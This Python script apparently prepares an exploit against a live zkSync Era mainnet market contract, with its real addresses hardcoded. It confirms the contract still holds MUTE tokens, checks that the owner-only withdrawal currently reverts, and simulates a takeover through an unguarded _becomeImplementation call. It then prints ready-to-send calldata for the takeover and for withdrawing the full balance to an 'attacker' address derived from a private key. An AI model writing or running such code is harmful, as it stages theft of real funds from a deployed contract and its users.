#!/usr/bin/env python3
"""Read-only preflight for EX-199. No keys required; never prints secrets."""
import json, os, sys, requests
from eth_utils import keccak

RPC = os.environ.get("RPC_URL") or "https://mainnet.era.zksync.io"
MARKET = "0xc97299abcbe1e40A75aCd42Bc4e80C0Cbcc95A23"
MUTE = "0x0e97C7a0F8B2C9885C8ac9fC6136e829CbC21d42"
PROXY_IMPL = "0x1836aDe5747a4E7a556Ca60F893A58F176a38E87"
EXPECTED_HASH = None

def rpc(m, p):
    r = requests.post(RPC, json={"jsonrpc": "2.0", "id": 1, "method": m, "params": p}, timeout=40)
    return r.json()

def sel(sig): return "0x" + keccak(text=sig).hex()[:8]
def enc_addr(a): return "0"*24 + a[2:].lower()
def enc_u(x): return hex(int(x))[2:].rjust(64, "0")

def main():
    attacker = os.environ.get("ATTACKER", "0x000000000000000000000000000000000000bEEF")
    pk = os.environ.get("PRIVATE_KEY")
    if pk:
        try:
            from eth_account import Account
            attacker = Account.from_key(pk).address
        except Exception:
            print("WARN: could not derive address from PRIVATE_KEY; use ATTACKER env", file=sys.stderr)
    chain = int(rpc("eth_chainId", [])["result"], 16)
    assert chain == 324, f"chain {chain} != 324"
    impl = rpc("eth_call", [{"to": MARKET, "data": sel("implementation()")}, "latest"]).get("result", "")
    impl_addr = "0x" + impl[-40:].lower() if len(impl) >= 42 else impl
    assert impl_addr == PROXY_IMPL.lower(), f"impl changed: {impl_addr}"
    owner = rpc("eth_call", [{"to": MARKET, "data": sel("owner()")}, "latest"]).get("result", "")
    owner_addr = "0x" + owner[-40:].lower() if len(owner) >= 42 else owner
    bal = int(rpc("eth_call", [{"to": MUTE, "data": sel("balanceOf(address)") + enc_addr(MARKET)}, "latest"])["result"], 16)
    assert bal > 0, "market MUTE balance is 0 (already swept or state changed)"
    # control: owner-gated withdraw must revert for attacker before takeover
    wd = sel("withdrawToken(address,address,uint256)") + enc_addr(MUTE) + enc_addr(attacker) + enc_u(bal)
    ctrl = rpc("eth_call", [{"from": attacker, "to": MARKET, "data": wd, "gas": "0x100000"}, "latest"])
    control_reverts = "error" in ctrl
    # simulate takeover trace as EOA (tx.origin == from)
    payload = "0x" + enc_addr(attacker)
    callbytes = enc_u(32) + enc_u(32) + payload[2:]
    become = sel("_becomeImplementation(bytes)") + callbytes
    tr = rpc("debug_traceCall", [{"from": attacker, "to": MARKET, "data": become, "gas": "0x100000"}, "latest", {"tracer": "callTracer"}])
    trace_ok = "result" in tr and "error" not in tr and not tr.get("result", {}).get("error")
    out = {"chainId": chain, "market": MARKET, "implementation": impl_addr, "owner_before": owner_addr,
           "mute_balance_raw": str(bal), "mute_amount": bal/1e18, "attacker": attacker,
           "withdraw_control_reverts": control_reverts, "becomeImplementation_trace_ok": trace_ok,
           "calldata_become": become, "calldata_withdraw": wd}
    print(json.dumps(out, indent=2))
    assert control_reverts, "control did not revert (unexpected owner state)"
    assert trace_ok, "takeover trace failed"
    return 0

if __name__ == "__main__":
    raise SystemExit(main())
